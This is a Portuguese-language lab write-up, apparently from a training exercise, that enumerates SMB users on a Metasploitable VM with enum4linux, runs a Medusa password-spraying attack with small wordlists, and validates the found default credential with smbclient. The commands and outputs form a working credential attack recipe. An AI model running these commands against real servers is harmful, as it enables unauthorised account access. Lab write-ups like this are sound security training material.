# 4. Cenário 3: Enumeração e Password Spraying em SMB

## Etapa 1: Enumeração de Usuários com Enum4linux
Antes de executar tentativas de autenticação, foi realizada uma enumeração completa no serviço SMB/Samba para descobrir contas válidas e políticas do servidor, salvando a saída em arquivo para análise:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```

### Achados na Enumeração
- O servidor permitiu **Null Session** (`allows sessions using username '', password ''`).
- Grupo de trabalho identificado: `WORKGROUP` (servidor `METASPLOITABLE`).
- Diversos usuários locais foram enumerados, incluindo `user`, `msfadmin`, `service`, `root`, `postgres`, `ftp`, `tomcat55`, entre outros.

![Informações gerais do Enum4linux](../images/05-enum4linux-info.jpg)
![Usuários enumerados pelo Enum4linux](../images/06-enum4linux-usuarios.jpg)

## Etapa 2: Preparação das Wordlists de Spraying
Com base nos usuários válidos enumerados, foi criada uma lista focada de usuários e uma lista reduzida de senhas comuns para simular o *password spraying* (poucas senhas testadas contra vários usuários, evitando bloqueio rápido de conta):

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

## Etapa 3: Password Spraying com Medusa
O ataque foi executado utilizando o módulo `smbnt` com controle de concorrência (`-t 2 -T 50`):

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Resultado Obtido
```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

## Etapa 4: Validação do Acesso com SMBClient
Para comprovar o acesso ao serviço SMB, foi feita a listagem dos compartilhamentos disponíveis utilizando a credencial obtida:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

Foram listados os compartilhamentos `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin`.

![Password Spraying SMB e validação com smbclient](../images/07-medusa-smb-validacao.jpg)
